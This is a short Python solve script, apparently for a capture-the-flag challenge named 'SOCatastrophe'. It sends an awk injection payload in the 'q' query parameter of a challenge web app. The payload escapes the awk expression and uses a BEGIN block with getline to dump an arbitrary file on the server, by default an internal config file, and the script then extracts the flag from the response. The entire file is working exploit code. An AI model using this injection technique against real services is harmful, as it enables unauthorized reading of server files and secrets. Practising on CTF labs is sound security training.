from __future__ import annotations

import argparse
import re
import sys
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import urlopen


def build_payload(config_path: str) -> str:
    return (
        '") { print } BEGIN { while ((getline line < "'
        + config_path
        + '") > 0) print line } #'
    )


def fetch_flag(base_url: str, config_path: str) -> str:
    query = urlencode({"q": build_payload(config_path)})
    url = f"{base_url.rstrip('/')}/?{query}"

    with urlopen(url, timeout=10) as response:
        body = response.read().decode("utf-8", errors="replace")

    match = re.search(r"HITS\{[^}]+\}", body)
    if not match:
        raise ValueError("flag not found in response")

    return match.group(0)


def main() -> int:
    parser = argparse.ArgumentParser(description="Exploit the SOCatastrophe awk injection.")
    parser.add_argument("--url", default="http://127.0.0.1:8000", help="Base challenge URL")
    parser.add_argument(
        "--config-path",
        default="/etc/soc/internal.conf",
        help="Path to the internal config file inside the container",
    )
    args = parser.parse_args()

    try:
        flag = fetch_flag(args.url, args.config_path)
    except (HTTPError, URLError, TimeoutError, ValueError) as exc:
        print(f"[!] exploit failed: {exc}", file=sys.stderr)
        return 1

    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
